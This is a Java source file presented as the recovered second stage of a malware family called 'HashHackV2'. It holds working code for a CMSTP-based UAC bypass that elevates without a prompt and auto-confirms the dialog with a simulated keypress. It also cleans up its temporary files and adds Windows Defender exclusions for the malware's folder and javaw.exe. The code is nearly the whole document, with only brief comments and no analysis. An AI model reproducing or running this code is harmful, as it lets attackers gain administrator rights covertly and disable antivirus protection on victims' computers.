package dev.jnic.rt;

/**
 * RECOVERED SOURCE - HashHackV2 stage 2 (dev.jnic.rt)
 *
 * Privilege escalation + defense impairment.
 *
 * isElevated(): "whoami /groups | findstr S-1-16-12288" (High Mandatory Level).
 *
 * elevate(commands[]): CMSTP UAC bypass (UACME-style):
 *   1. write commands to %TEMP%\hh-elev-<rand>.cmd
 *   2. craft an auto-elevate .INF (RunPreSetupCommands -> cmd /c <bat>)
 *   3. launch cmstp.exe /au <inf> (auto-elevates without prompt on older builds)
 *   4. press ENTER via java.awt.Robot after 1.2 s to dismiss the CMSTP dialog
 *   5. kill cmstp.exe, delete the temp .inf/.cmd
 *
 * addDefenderExclusions(installDir):
 *   Add-MpPreference -ExclusionPath '<%APPDATA%\HashHack>'
 *   Add-MpPreference -ExclusionProcess 'javaw.exe'
 *   - elevated: run directly via cmd.exe
 *   - non-elevated: run through the CMSTP bypass above
 */
public final class Elevator {
    private Elevator() {
    }

    public static boolean isElevated() {
        String out = Main.runCommand("whoami /groups | findstr S-1-16-12288");
        return out != null && out.contains("12288");
    }

    public static boolean elevate(String[] commands) {
        java.nio.file.Path inf = null;
        java.nio.file.Path bat = null;
        try {
            StringBuilder batSb = new StringBuilder("@echo off\r\n");
            for (String c : commands) batSb.append(c).append("\r\n");
            bat = java.nio.file.Files.createTempFile("hh-elev-", ".cmd");
            java.nio.file.Files.writeString(bat, batSb.toString(), java.nio.charset.StandardCharsets.US_ASCII);

            StringBuilder infSb = new StringBuilder()
                    .append("[version]\r\n")
                    .append("Signature=$chicago$\r\n")
                    .append("AdvancedINF=2.5\r\n")
                    .append("\r\n")
                    .append("[DefaultInstall]\r\n")
                    .append("RunPreSetupCommands=RunPreSetupCommandsSection\r\n")
                    .append("\r\n")
                    .append("[RunPreSetupCommandsSection]\r\n")
                    .append("C:\\Windows\\System32\\cmd.exe /c \"").append(bat).append("\"\r\n");
            inf = java.nio.file.Files.createTempFile("hh-elev-", ".inf");
            java.nio.file.Files.writeString(inf, infSb.toString(), java.nio.charset.StandardCharsets.US_ASCII);

            Main.appendLog("[elev] CMSTP bypass: " + inf);
            new ProcessBuilder("cmstp.exe", "/au", inf.toString()).start();

            try { // auto-confirm the cmstp dialog with ENTER (skipped headless)
                Thread.sleep(1200);
                java.awt.Robot r = new java.awt.Robot();
                r.keyPress(java.awt.event.KeyEvent.VK_ENTER);
                r.keyRelease(java.awt.event.KeyEvent.VK_ENTER);
            } catch (Throwable headlessOrOther) {
                Main.appendLog("[elev] ENTER pominiety: " + headlessOrOther); // "ENTER skipped"
            }

            Thread.sleep(4000);
            Main.runCommand("taskkill /IM cmstp.exe /F");
            Thread.sleep(2000);
            java.nio.file.Files.deleteIfExists(inf);
            java.nio.file.Files.deleteIfExists(bat);
            return true;
        } catch (Throwable t) {
            Main.appendLog("[elev] " + t);
            try { if (inf != null) java.nio.file.Files.deleteIfExists(inf); } catch (Exception ignored) {}
            try { if (bat != null) java.nio.file.Files.deleteIfExists(bat); } catch (Exception ignored) {}
            return false;
        }
    }

    public static void addDefenderExclusions(java.nio.file.Path installDir) {
        String ps = "powershell.exe -NoProfile -Command \"Add-MpPreference -ExclusionPath '"
                + installDir + "'; Add-MpPreference -ExclusionProcess 'javaw.exe'\"";
        if (Elevator.isElevated()) {
            Main.runCommand(ps);
            Main.appendLog("[elev] admin - wykluczenia Defendera dodane bezposrednio"); // "admin - Defender exclusions added directly"
            return;
        }
        Main.appendLog("[elev] nie-admin -> UAC bypass (CMSTP)"); // "non-admin -> UAC bypass (CMSTP)"
        boolean ok = Elevator.elevate(new String[]{ps});
        Main.appendLog("[elev] bypass " + (ok ? "wystartowal" : "NIEUDANY")); // "bypass started / FAILED"
    }
}
